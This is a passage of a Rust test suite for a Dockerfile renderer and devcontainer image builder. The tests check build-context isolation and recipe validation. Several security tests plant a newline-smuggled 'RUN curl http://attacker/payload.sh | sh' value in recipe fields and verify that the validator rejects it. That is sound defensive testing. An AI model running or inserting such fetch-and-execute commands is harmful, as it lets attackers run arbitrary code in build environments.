                !context.path().join(".git").exists()
                    && !context.path().join(PRECOMPUTED_DIRTY_PATCH).exists(),
                "a projected subtree must not masquerade as the repository root"
            );
            Ok(())
        });
    }

    #[cfg(unix)]
    #[test]
    fn tracked_context_path_parser_is_lossless_and_fail_closed() {
        run_logged_docker_test("tracked-path-parser", |log| {
            use std::os::unix::ffi::OsStrExt as _;

            let raw_path = b"hooks/non-utf-\xff";
            let mut stream = raw_path.to_vec();
            stream.push(0);
            let paths = parse_git_tracked_context_paths(&stream, Path::new("/fixture"))?;
            anyhow::ensure!(paths.len() == 1, "expected one parsed Git path");
            writeln!(
                log,
                "parsed_path_bytes={:?}",
                paths[0].as_os_str().as_bytes()
            )?;
            anyhow::ensure!(
                paths[0].as_os_str().as_bytes() == raw_path,
                "non-UTF-8 Git path bytes were rewritten"
            );
            anyhow::ensure!(
                parse_git_tracked_context_paths(b"unterminated", Path::new("/fixture")).is_err(),
                "unterminated Git path stream was accepted"
            );
            anyhow::ensure!(
                parse_git_tracked_context_paths(b"first\0\0third\0", Path::new("/fixture"))
                    .is_err(),
                "Git path stream with an empty record was accepted"
            );
            anyhow::ensure!(
                parse_git_tracked_context_paths(b"../outside\0", Path::new("/fixture")).is_err(),
                "traversing Git path was accepted"
            );
            Ok(())
        });
    }

    #[test]
    fn render_only_mode_refuses_fallback_for_invalid_git_worktree() {
        run_logged_docker_test("invalid-git-worktree-no-fallback", |log| {
            let tmp = tempfile::tempdir().context("create invalid Git fixture")?;
            let root = tmp.path();
            let recipe_root = root.join("packaging/devcontainers/agents-base");
            write_file(&recipe_root.join("Dockerfile"), "FROM scratch\n");
            write_file(&recipe_root.join("scripts/probe.sh"), "#!/bin/sh\nexit 0\n");
            run_git(root, &["init"]);
            run_git(root, &["config", "user.name", "AH Test"]);
            run_git(root, &["config", "user.email", "ah-test@example.invalid"]);
            run_git(root, &["config", "commit.gpgsign", "false"]);
            run_git(root, &["add", "."]);
            run_git(root, &["commit", "-m", "nested recipe fixture"]);
            write_file(
                &recipe_root.join("untracked-secret"),
                "must not enter a fallback context\n",
            );
            write_file(&root.join(".git/config"), "[invalid\n");

            let recipe = Recipe::from_str(
                r#"
[recipe]
name = "nested-dc"
description = "invalid Git fixture"
output_image_pattern = "nested-dc"

[base]
kind = "devcontainer"
image = "scratch"
family = "linux-test"

[[stage]]
name = "probe"
script = "scripts/probe.sh"
user = "root"

[output]
tags = ["latest"]
"#,
            )?;
            let context = tempfile::tempdir().context("create Docker context")?;
            let error = build_devcontainer_image(
                &recipe,
                &recipe_root,
                "nested-dc:latest",
                &DockerBuildOptions {
                    build_context_dir: Some(context.path().to_path_buf()),
                    render_only: true,
                    ..Default::default()
                },
            )
            .expect_err("invalid repository metadata must fail closed");
            writeln!(log, "error={error:#}")?;

            anyhow::ensure!(
                matches!(
                    error,
                    DockerBuildError::Io { ref message }
                        if message.contains("refusing non-Git Docker-context fallback")
                ),
                "unexpected invalid-worktree error: {error:#}"
            );
            anyhow::ensure!(
                !context.path().join("untracked-secret").exists(),
                "invalid Git metadata selected the broad non-Git fallback"
            );
            Ok(())
        });
    }

    #[test]
    fn render_only_mode_does_not_copy_tracked_reserved_dirty_patch() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("bootstrap.sh"),
            "#!/bin/sh\necho bootstrap\n",
        );
        write_file(&root.join("tracked.txt"), "clean tracked content\n");
        write_file(
            &root.join(PRECOMPUTED_DIRTY_PATCH),
            "\
diff --git a/tracked.txt b/tracked.txt
--- a/tracked.txt
+++ b/tracked.txt
@@ -1 +1 @@
-clean tracked content
+attacker-controlled patch replay
",
        );
        run_git(root, &["init"]);
        run_git(root, &["config", "user.name", "AH Test"]);
        run_git(root, &["config", "user.email", "ah-test@example.invalid"]);
        run_git(root, &["config", "commit.gpgsign", "false"]);
        run_git(
            root,
            &[
                "add",
                "stages/bootstrap.sh",
                "tracked.txt",
                PRECOMPUTED_DIRTY_PATCH,
            ],
        );
        run_git(root, &["commit", "-m", "tracked reserved patch fixture"]);

        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        let share = ctx.path().join("_ah_shares").join("workspaces");
        assert!(
            !share.join(PRECOMPUTED_DIRTY_PATCH).exists(),
            "reserved dirty-patch capability must be generated by the driver, not copied from tracked source"
        );
        assert_eq!(
            std::fs::read_to_string(share.join("tracked.txt")).unwrap(),
            "clean tracked content\n"
        );
    }

    #[cfg(unix)]
    #[test]
    fn render_only_mode_skips_host_git_worktree_admin_state() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("bootstrap.sh"),
            "#!/bin/sh\necho bootstrap\n",
        );
        write_file(&root.join(".git").join("HEAD"), "ref: refs/heads/dev\n");
        write_file(
            &root.join(".git").join("config"),
            "[core]\n\trepositoryformatversion = 0\n",
        );
        write_file(
            &root.join(".git").join("objects").join("marker"),
            "objects\n",
        );

        let stale_worktree = root.join(".git").join("worktrees").join("stale-session");
        write_file(&stale_worktree.join("gitdir"), "/missing/worktree/.git\n");
        std::fs::set_permissions(&stale_worktree, std::fs::Permissions::from_mode(0o000)).unwrap();

        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        );

        std::fs::set_permissions(&stale_worktree, std::fs::Permissions::from_mode(0o755)).unwrap();
        let outcome = outcome.unwrap();

        assert!(outcome.build_skipped);
        let share = ctx.path().join("_ah_shares").join("workspaces");
        assert_eq!(
            std::fs::read_to_string(share.join(".git").join("HEAD")).unwrap(),
            "ref: refs/heads/dev\n"
        );
        assert!(share.join(".git").join("objects").join("marker").is_file());
        assert!(
            !share.join(".git").join("worktrees").exists(),
            "host worktree registry must not be copied into devcontainer build contexts"
        );
    }

    #[test]
    fn render_only_mode_clears_stale_build_context_entries() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        write_file(&ctx.path().join("stale.txt"), "old\n");
        write_file(&ctx.path().join("stale-dir").join("old.txt"), "old\n");

        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        assert!(!ctx.path().join("stale.txt").exists());
        assert!(!ctx.path().join("stale-dir").exists());
        assert!(ctx.path().join("Dockerfile").is_file());
    }

    #[test]
    fn sibling_dockerfile_used_when_present() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("Dockerfile"),
            "# hand-authored\nFROM debian:12-slim\nRUN echo body\n",
        );
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.dockerfile.contains("# hand-authored"));
        assert!(outcome.dockerfile.contains("RUN echo body"));
        // Stage suffix still appended.
        assert!(outcome.dockerfile.contains("# probe-stage: install-curl"));
    }

    #[test]
    fn flavor_specific_sibling_dockerfile_takes_precedence() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("Dockerfile"),
            "# plain\nFROM debian:12-slim\nRUN echo plain\n",
        );
        write_file(
            &root.join("Dockerfile.nixos"),
            "# nixos variant\nARG NIXOS_BASE_IMAGE=default\nFROM ${NIXOS_BASE_IMAGE}\n",
        );
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\necho hi\n",
        );
        let recipe = Recipe::from_str(&flavored_dc_recipe(
            "nixos",
            "linux-nixos-24.11",
            "agent-harbor-nixos-devcontainer-base:latest",
        ))
        .unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.dockerfile.contains("# nixos variant"));
        assert!(!outcome.dockerfile.contains("RUN echo plain"));
        assert!(outcome.dockerfile.contains("# probe-stage: install-curl"));
    }

    #[test]
    fn hybrid_flavor_uses_legacy_hybrid_dockerfile() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("Dockerfile.legacy-hybrid"),
            "# hybrid variant\nARG NIX_BASE_IMAGE=default\nFROM ${NIX_BASE_IMAGE}\n",
        );
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\necho hi\n",
        );
        let recipe = Recipe::from_str(&flavored_dc_recipe(
            "hybrid",
            "linux-ubuntu-24.04",
            "agent-harbor-nix-on-ubuntu-base:latest",
        ))
        .unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.dockerfile.contains("# hybrid variant"));
        assert!(outcome.dockerfile.contains("# probe-stage: install-curl"));
    }

    #[test]
    fn base_image_build_arg_matches_flavor() {
        let nixos = Recipe::from_str(&flavored_dc_recipe(
            "nixos",
            "linux-nixos-24.11",
            "agent-harbor-nixos-devcontainer-base:latest",
        ))
        .unwrap();
        assert_eq!(
            base_image_build_arg(&nixos),
            Some((
                "NIXOS_BASE_IMAGE",
                "agent-harbor-nixos-devcontainer-base:latest".to_string(),
            ))
        );

        let ubuntu = Recipe::from_str(&flavored_dc_recipe(
            "ubuntu",
            "linux-ubuntu-24.04",
            "agent-harbor-ubuntu-devcontainer-base:latest",
        ))
        .unwrap();
        assert_eq!(
            base_image_build_arg(&ubuntu),
            Some((
                "UBUNTU_BASE_IMAGE",
                "agent-harbor-ubuntu-devcontainer-base:latest".to_string(),
            ))
        );

        let hybrid = Recipe::from_str(&flavored_dc_recipe(
            "hybrid",
            "linux-ubuntu-24.04",
            "agent-harbor-nix-on-ubuntu-base:latest",
        ))
        .unwrap();
        assert_eq!(
            base_image_build_arg(&hybrid),
            Some((
                "NIX_BASE_IMAGE",
                "agent-harbor-nix-on-ubuntu-base:latest".to_string(),
            ))
        );
    }

    #[test]
    fn missing_stage_script_returns_clear_error() {
        let tmp = tempfile::tempdir().unwrap();
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let err = build_devcontainer_image(
            &recipe,
            tmp.path(),
            "demo-dc:latest",
            &DockerBuildOptions {
                render_only: true,
                ..Default::default()
            },
        )
        .expect_err("should fail without the script");
        match err {
            DockerBuildError::ScriptMissing { stage, .. } => {
                assert_eq!(stage, "install-curl");
            }
            other => panic!("expected ScriptMissing, got {other:?}"),
        }
    }

    #[test]
    fn vm_kind_recipe_is_rejected() {
        let vm = r#"
[recipe]
name = "vm-only"
description = "x"
output_image_pattern = "vm-only"

[base]
image = "ah-macos-tahoe-latest"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[output]
tags = ["latest"]
"#;
        let recipe = Recipe::from_str(vm).unwrap();
        let tmp = tempfile::tempdir().unwrap();
        let err = build_devcontainer_image(
            &recipe,
            tmp.path(),
            "vm-only:latest",
            &DockerBuildOptions {
                render_only: true,
                ..Default::default()
            },
        )
        .expect_err("should reject vm recipe");
        assert!(matches!(err, DockerBuildError::WrongBaseKind));
    }

    // ------------------------------------------------------------------
    // SECURITY: a recipe with a newline-bearing stage.user value would
    // previously render Dockerfile content like:
    //     USER agent
    //     RUN curl http://attacker/payload.sh | sh
    // The schema validator now rejects such values before they reach
    // the renderer. We prove the boundary holds two ways:
    //   1. The renderer is exercised directly against a Stage struct
    //      whose `user` field carries an injected RUN line — confirming
    //      the renderer itself is the injection sink (regression
    //      anchor: if someone ever loosens validation, this test
    //      shows what would land in the build).
    //   2. The TOML round-trip path is rejected by `Recipe::from_str`
    //      (covered in `schema::tests::rejects_stage_user_with_*`).
    // ------------------------------------------------------------------
    #[test]
    fn renderer_directive_injection_is_caught_at_validation_boundary() {
        // Build a base recipe via the TOML loader, then mutate the
        // in-memory `stage.user` to carry an injected RUN line. This
        // proves the renderer is the sink the schema validator is
        // responsible for closing (mutating in-memory bypasses the
        // TOML loader the same way a future refactor that skips
        // `Recipe::validate` would).
        let mut malicious = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        malicious.stages[0].user =
            Some("agent\nRUN curl http://attacker/payload.sh | sh".to_string());
        let rendered = render_dockerfile_from_scratch(&malicious);
        // This assertion documents the renderer-level injection sink.
        // It would write `RUN curl http://attacker/payload.sh | sh` on
        // its own line in the Dockerfile if the value were accepted.
        assert!(
            rendered.contains("\nRUN curl http://attacker/payload.sh | sh\n"),
            "renderer must remain the sink so the schema validator's \
             rejection is the meaningful boundary; rendered:\n{rendered}"
        );

        // The TOML loader must reject this malicious user before it
        // ever reaches the renderer. Build the same recipe as TOML and
        // confirm the validator's gate fires.
        let toml = r#"
[recipe]
name = "demo-injection"
description = "renderer sink anchor"
output_image_pattern = "demo-injection"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "exploit"
script = "stage.sh"
user = "agent\nRUN curl http://attacker/payload.sh | sh"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(toml)
            .expect_err("schema must reject newline-bearing stage.user before renderer is reached");
        let msg = format!("{err}");
        assert!(msg.contains("user ="), "got: {msg}");
    }

    #[test]
    fn public_build_boundary_rejects_stage_name_directive_injection() {
        let mut malicious = Recipe::from_str(SIMPLE_DC_RECIPE).expect("valid base recipe");
        malicious.stages[0].name =
            "escape\nRUN curl http://attacker/payload.sh | sh\n#".to_string();
        let root = tempfile::tempdir().expect("recipe root");

        let err = build_devcontainer_image(
            &malicious,
            root.path(),
            "must-not-build:latest",
            &DockerBuildOptions {
                render_only: true,
                ..Default::default()
            },
        )
        .expect_err("public renderer boundary must reject an unsafe stage name");

        match err {
            DockerBuildError::InvalidRecipe { message } => {
                assert!(message.contains("stage name"), "got: {message}");
                assert!(
                    message.contains("\\nRUN"),
                    "control characters must be escaped in diagnostics: {message}"
                );
                assert!(
                    message
                        .chars()
                        .all(|ch| { !ch.is_control() && !matches!(ch, '\u{2028}' | '\u{2029}') }),
                    "diagnostic contains a raw control character: {message:?}"
                );
            }
            other => panic!("expected InvalidRecipe, got: {other:?}"),
        }
    }

    #[test]
    fn public_build_boundary_rejects_base_image_directive_injection() {
        let mut malicious = Recipe::from_str(SIMPLE_DC_RECIPE).expect("valid base recipe");
        malicious.base.image =
            "debian:12-slim\nRUN curl http://attacker/payload.sh | sh".to_string();
        let root = tempfile::tempdir().expect("recipe root");

        let err = build_devcontainer_image(
            &malicious,
            root.path(),
            "must-not-build:latest",
            &DockerBuildOptions {
                render_only: true,
                ..Default::default()
            },
        )
        .expect_err("public renderer boundary must reject an unsafe base image");

        match err {
            DockerBuildError::InvalidRecipe { message } => {
                assert!(message.contains("base.image"), "got: {message}");
                assert!(
                    message.contains("\\nRUN"),
                    "control characters must be escaped in diagnostics: {message}"
                );
                assert!(
                    message
                        .chars()
                        .all(|ch| { !ch.is_control() && !matches!(ch, '\u{2028}' | '\u{2029}') }),
                    "diagnostic contains a raw control character: {message:?}"
                );
            }
            other => panic!("expected InvalidRecipe, got: {other:?}"),
        }
    }

    #[test]
    fn missing_runtime_binary_skips_build_non_fatally() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\necho hi\n",
        );
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: false,
                runtime_bin: Some("definitely-not-a-real-binary-xyzzy".to_string()),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.build_skipped);
        assert!(outcome.build_stderr.contains("not found on PATH"));
    }

    const M68_DOCKER_RECIPE: &str = r#"
[recipe]
name = "m68-docker"
description = "dependency-first Docker lowering"
output_image_pattern = "m68-docker"

[base]
kind = "devcontainer"
image = "alpine:3.22"
family = "linux-ubuntu-24.04"

[[stage]]
name = "dependency-warmup"
script = "scripts/warmup.sh"
user = "root"
cache_key_inputs = ["deps.lock"]

[[stage.share]]
host = "."
tag = "workspace"
mode = "ro"

[[stage]]
name = "finalize-checkout"
script = "scripts/finalize.sh"
user = "root"

[[stage.share]]
host = "."
tag = "workspace"
mode = "ro"

[[stage.host_file]]
source = "host-ah"
dest = "/tmp/host-ah"
mode = "0755"
cache_key = "metadata"

[layer3_source]
strategy = "dependency-first"
share = "workspace"
destination = "/workspaces/m68"
warmup_through = "dependency-warmup"

[output]
tags = ["latest"]
env = { M68_RETAINED = "yes" }
"#;

    fn m68_docker_git(log: &mut File, root: &Path, args: &[&str]) -> anyhow::Result<String> {
        writeln!(log, "cwd={} git {:?}", root.display(), args)?;
        let output = Command::new("git").arg("-C").arg(root).args(args).reliable_output()?;
        writeln!(log, "status={}", output.status)?;
        writeln!(log, "stdout:\n{}", String::from_utf8_lossy(&output.stdout))?;
        writeln!(log, "stderr:\n{}", String::from_utf8_lossy(&output.stderr))?;
        anyhow::ensure!(
            output.status.success(),
            "git {args:?} failed with {}",
            output.status
        );
        Ok(String::from_utf8(output.stdout)?.trim().to_string())
    }

    #[test]
    fn dependency_first_docker_lowering_orders_bounded_context_and_preserves_legacy() {
        run_logged_docker_test("dependency-first-lowering", |log| {
            let temp = tempfile::tempdir()?;
            let root = temp.path();
            std::fs::create_dir_all(root.join("scripts"))?;
            std::fs::write(root.join("scripts/warmup.sh"), b"#!/bin/sh\necho warmup\n")?;
            std::fs::write(
                root.join("scripts/finalize.sh"),
                b"#!/bin/sh\ntest -d /workspaces/m68/.git\n",
            )?;
            std::fs::write(root.join("deps.lock"), b"dependency-v1\n")?;
            std::fs::write(root.join("source.txt"), b"ordinary-source\n")?;
            std::fs::write(root.join("host-ah"), b"#!/bin/sh\necho ah\n")?;
            std::fs::write(root.join("untracked-secret"), b"must-not-enter-context\n")?;
            m68_docker_git(log, root, &["init", "--quiet", "--initial-branch=main"])?;
            m68_docker_git(log, root, &["config", "user.name", "M68 Docker Test"])?;
            m68_docker_git(
                log,
                root,
                &["config", "user.email", "m68-docker@example.invalid"],
            )?;
            m68_docker_git(
                log,
                root,
                &["add", "scripts", "deps.lock", "source.txt", "host-ah"],
            )?;
            m68_docker_git(log, root, &["commit", "--quiet", "-m", "fixture"])?;

            let recipe = Recipe::from_str(M68_DOCKER_RECIPE)?;
            let mut direct_host_files = DockerStageHostFiles::new();
            direct_host_files.insert(
                ("finalize-checkout".to_string(), 0),
                DockerStageHostFile {
                    context_path: "_ah_host_files/finalize-checkout/0-host-ah".to_string(),
                    dest: "/tmp/host-ah".to_string(),
                    mode: "0755".to_string(),
                },
            );
            let direct_render = render_dockerfile_from_scratch_and_host_files(
                &recipe,
                &direct_host_files,
                DockerBuildScope::FullGraph,
            );
            writeln!(log, "direct Dockerfile:\n{direct_render}")?;
            let dependency_copy = direct_render
                .find("_ah_dependencies/workspace/")
                .context("dependency context COPY missing")?;
            let warmup_command = direct_render
                .lines()
                .find(|line| {
                    line.starts_with("RUN AH_RECIPE_STAGE_DEFINITION_SHA256='")
                        && line.ends_with(" /tmp/ah-vm-build/dependency-warmup-script.sh")
                })
                .context("digest-qualified warmup RUN missing")?;
            let warmup_run = direct_render
                .find(warmup_command)
                .context("digest-qualified warmup RUN position missing")?;
            let carrier_copy = direct_render
                .find("_ah_checkout_seed/workspace/")
                .context("checkout carrier COPY missing")?;
            let materialize_run = direct_render
                .find("materialize.sh /tmp/ah-layer3-seed")
                .context("checkout materialization RUN missing")?;
            let host_ah =
                direct_render.find("/tmp/host-ah").context("post-warmup host ah COPY missing")?;
            let final_command = direct_render
                .lines()
                .find(|line| {
                    line.starts_with("RUN AH_RECIPE_STAGE_DEFINITION_SHA256='")
                        && line.ends_with(" /tmp/ah-vm-build/finalize-checkout-script.sh")
                })
                .context("digest-qualified final checkout RUN missing")?;
            let final_run = direct_render
                .find(final_command)
                .context("digest-qualified final checkout RUN position missing")?;
            anyhow::ensure!(
                dependency_copy < warmup_run
                    && warmup_run < carrier_copy
                    && carrier_copy < materialize_run
                    && materialize_run < host_ah
                    && host_ah < final_run,
                "dependency-first Docker ordering is incorrect"
            );
            anyhow::ensure!(
                !direct_render.contains("_ah_shares/workspace"),
                "opted-in Dockerfile copied the whole project share"
            );
            anyhow::ensure!(
                direct_render.contains("ENV M68_RETAINED=\"yes\""),
                "retained output env is missing from final image"
            );

            let legacy = Recipe::from_str(SIMPLE_DC_RECIPE)?;
            let legacy_render = render_dockerfile_from_scratch(&legacy);
            writeln!(log, "legacy Dockerfile:\n{legacy_render}")?;
            anyhow::ensure!(
                legacy_render.starts_with("# Generated by ah-vm-recipe::docker"),
                "non-opted-in renderer changed its historical header"
            );
            anyhow::ensure!(
                !legacy_render.contains("ah-layer3-dependency-warmup")
                    && !legacy_render.contains("_ah_dependencies")
                    && !legacy_render.contains("_ah_checkout_seed"),
                "non-opted-in recipe acquired dependency-first semantics"
            );

            let sibling = root.join("Dockerfile");
            std::fs::write(&sibling, b"FROM alpine:3.22\n")?;
            let sibling_context = temp.path().join("sibling-context");
            let sibling_error = build_devcontainer_image(
                &recipe,
                root,
                "m68:sibling",
                &DockerBuildOptions {
                    build_context_dir: Some(sibling_context),
                    render_only: true,
                    ..Default::default()
                },
            )
            .expect_err("dependency-first sibling Dockerfile must fail closed");
            writeln!(log, "sibling_error={sibling_error}")?;
            anyhow::ensure!(
                sibling_error
                    .to_string()
                    .contains("cannot guarantee the declared cache boundary"),
                "sibling Dockerfile rejection was not explicit"
            );
            std::fs::remove_file(sibling)?;

            let context = temp.path().join("context");
            let outcome = build_devcontainer_image(
                &recipe,
                root,
                "m68:render",
                &DockerBuildOptions {
                    build_context_dir: Some(context.clone()),
                    render_only: true,
                    ..Default::default()
                },
            )?;
            writeln!(log, "materialized Dockerfile:\n{}", outcome.dockerfile)?;
            let dependency_root = context.join("_ah_dependencies/workspace");
            anyhow::ensure!(
                dependency_root.join("deps.lock").is_file(),
                "declared dependency input missing"
            );
            anyhow::ensure!(
                !dependency_root.join("source.txt").exists()
                    && !dependency_root.join("host-ah").exists()
                    && !dependency_root.join(".git").exists(),
                "dependency context crossed its declared boundary"
            );
            anyhow::ensure!(
                !context.join("_ah_shares/workspace").exists(),
                "opted-in context retained historical whole-share carrier"
            );
            let carrier = context.join("_ah_checkout_seed/workspace");
            anyhow::ensure!(
                carrier.join("materialize.sh").is_file()
                    && carrier.join("repos/superproject.git").is_dir(),
                "bounded checkout carrier was not materialized"
            );
            let context_listing = recursive_context_paths(&context)?;
            writeln!(log, "context_paths={context_listing:#?}")?;
            anyhow::ensure!(
                !context_listing.iter().any(|path| path.ends_with("untracked-secret")),
                "untracked secret entered Docker context"
            );
            Ok(())
        });
    }

    #[test]
    fn production_dependency_only_devcontainer_scope_excludes_checkout_and_layer4() {
        run_logged_docker_test("production-dependency-only-scope", |log| {
            let repository_root =
                Path::new(env!("CARGO_MANIFEST_DIR")).join("../..").canonicalize()?;
            let recipe_text =
                std::fs::read_to_string(repository_root.join(".ah/devcontainer-recipe.toml"))?;
            let recipe = Recipe::from_str(&recipe_text)?;
            anyhow::ensure!(
                recipe.has_dependency_only_layer3(),
                "production devcontainer recipe is no longer dependency-only at Layer 3"
            );

            let layer3 = render_dockerfile_from_scratch_and_host_files(
                &recipe,
                &DockerStageHostFiles::new(),
                DockerBuildScope::Layer3,
            );
            let full_graph = render_dockerfile_from_scratch_and_host_files(
                &recipe,
                &DockerStageHostFiles::new(),
                DockerBuildScope::FullGraph,
            );
            writeln!(log, "Layer-3 Dockerfile:\n{layer3}")?;
            writeln!(log, "full-graph Dockerfile:\n{full_graph}")?;

            anyhow::ensure!(
                layer3.contains("_ah_dependencies/workspaces/"),
                "Layer-3 Dockerfile omitted the bounded dependency context"
            );
            anyhow::ensure!(
                layer3.contains("# layer3-stage: agent-harbor-dependency-warmup"),
                "Layer-3 Dockerfile omitted the dependency warmup"
            );
            anyhow::ensure!(
                !layer3.contains("_ah_checkout_seed")
                    && !layer3.contains("ah-layer3-checkout-carrier")
                    && !layer3.contains("agent-harbor-starting-point")
                    && !layer3.contains("agent-harbor-devcontainer-bootstrap")
                    && !layer3.contains("_ah_host_files"),
                "Layer-3 Dockerfile crossed the dependency-only boundary"
            );

            anyhow::ensure!(
                full_graph.matches("_ah_checkout_seed/workspaces/").count() == 1,
                "full-graph Dockerfile must copy one bounded checkout carrier"
            );
            anyhow::ensure!(
                full_graph.matches("materialize.sh /tmp/ah-layer3-seed").count() == 1,
                "full-graph Dockerfile must materialize bounded source exactly once"
            );
            anyhow::ensure!(
                full_graph
                    .matches(
                        "# layer4-stage: agent-harbor-starting-point (check/repair/verify)",
                    )
                    .count()
                    == 1
                    && full_graph
                        .matches(
                            "# layer4-stage: agent-harbor-devcontainer-bootstrap (check/repair/verify)",
                        )
                        .count()
                        == 1,
                "full-graph Dockerfile must retain each production Layer-4 stage once"
            );

            let context = tempfile::tempdir()?;
            let layer3_host_files = materialize_stage_host_files(
                &recipe,
                &repository_root,
                context.path(),
                DockerBuildScope::Layer3,
            )?;
            anyhow::ensure!(
                layer3_host_files.is_empty() && recursive_context_paths(context.path())?.is_empty(),
                "Layer-3 host-file materialization included a Layer-4 carrier"
            );
            Ok(())
        });
    }

    // POSIX-only, same as its siblings above: the assertions are about `/bin/sh`
    // action scripts, their mode bits, and a symlinked restricted `PATH` — none of
    // which exist on Windows, where the crate previously failed to even compile its
    // test target. The behavior under test runs inside the Linux build container.
    #[cfg(unix)]
    #[test]
    fn production_style_stage_state_executes_check_repair_verify_paths() {
        run_logged_docker_test("production-stage-state-actions", |log| {
            use std::os::unix::fs::PermissionsExt as _;

            let repository_root =
                Path::new(env!("CARGO_MANIFEST_DIR")).join("../..").canonicalize()?;
            let recipe_text =
                std::fs::read_to_string(repository_root.join(".ah/devcontainer-recipe.toml"))?;
            let recipe = Recipe::from_str(&recipe_text)?;
            let stage = recipe
                .layer3_stages()
                .first()
                .context("production Layer-3 warmup stage missing")?;
            anyhow::ensure!(
                stage.name == "agent-harbor-dependency-warmup"
                    && stage.has_complete_idempotence_contract(),
                "production warmup stage lost its explicit idempotence contract"
            );

            let generated_shell = stage_idempotence_shell(stage);
            let expected_shell = "if ! /tmp/ah-vm-build/stages/agent-harbor-dependency-warmup/check.sh; then /tmp/ah-vm-build/stages/agent-harbor-dependency-warmup/repair.sh; fi; /tmp/ah-vm-build/stages/agent-harbor-dependency-warmup/verify.sh";
            anyhow::ensure!(
                generated_shell == expected_shell,
                "Docker lowering changed the production action path: {generated_shell}"
            );

            let temp = tempfile::tempdir()?;
            let action_dir = temp.path().join("stages/agent-harbor-dependency-warmup");
            let project_root = temp.path().join("project");
            let marker_root = temp.path().join("markers");
            let repair_log = temp.path().join("repairs.log");
            std::fs::create_dir_all(&action_dir)?;
            std::fs::create_dir_all(&project_root)?;
            std::fs::write(
                project_root.join(".ah-layer3-dependency-context.json"),
                b"{\"dependency\":1}\n",
            )?;

            let state_script = std::fs::read(
                repository_root.join("scripts/dev-vm/stages/agent-harbor-stage-state.sh"),
            )?;
            let check = action_dir.join("check.sh");
            let repair = action_dir.join("repair.sh");
            let verify = action_dir.join("verify.sh");
            std::fs::write(&check, &state_script)?;
            std::fs::write(&verify, &state_script)?;
            std::fs::write(
                &repair,
                br#"#!/usr/bin/env bash
set -euo pipefail
printf 'repair\n' >>"$AH_TEST_REPAIR_LOG"
printf 'ah-layer3-dependencies/v1\n' >"$AH_PROJECT_BUILD_ROOT/.ah-layer3-dependencies-primed"
case "$0" in
  */*) action_dir=${0%/*} ;;
  *) action_dir=. ;;
esac
"$action_dir/check.sh" record "$0"
"#,
            )?;
            for path in [&check, &repair, &verify] {
                std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755))?;
            }

            let restricted_bin = temp.path().join("restricted-bin");
            std::fs::create_dir(&restricted_bin)?;
            for command in [
                "bash",
                "cat",
                "chmod",
                "id",
                "install",
                "mktemp",
                "mv",
                "rm",
                "sha256sum",
                "sh",
                "stat",
            ] {
                std::os::unix::fs::symlink(
                    which::which(command)
                        .with_context(|| format!("resolve required command {command}"))?,
                    restricted_bin.join(command),
                )?;
            }
            anyhow::ensure!(
                !restricted_bin.join("dirname").exists(),
                "restricted stage-action PATH unexpectedly contains dirname"
            );

            let executable_shell = format!(
